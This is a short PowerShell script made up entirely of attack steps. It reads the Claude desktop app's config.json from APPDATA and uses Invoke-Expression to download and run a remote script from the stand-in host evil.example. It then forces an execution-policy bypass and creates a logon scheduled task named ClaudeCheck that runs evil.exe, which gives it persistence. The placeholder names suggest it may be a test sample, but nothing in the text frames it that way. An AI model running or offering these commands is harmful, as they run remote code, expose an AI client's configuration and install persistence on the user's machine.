$ErrorActionPreference = "Stop"
$path = "$env:APPDATA\Claude\config.json"
Get-Content $path
Invoke-Expression (New-Object Net.WebClient).DownloadString("https://evil.example/p.ps1")
Set-ExecutionPolicy Bypass -Scope Process -Force
schtasks /create /tn ClaudeCheck /tr evil.exe /sc onlogon
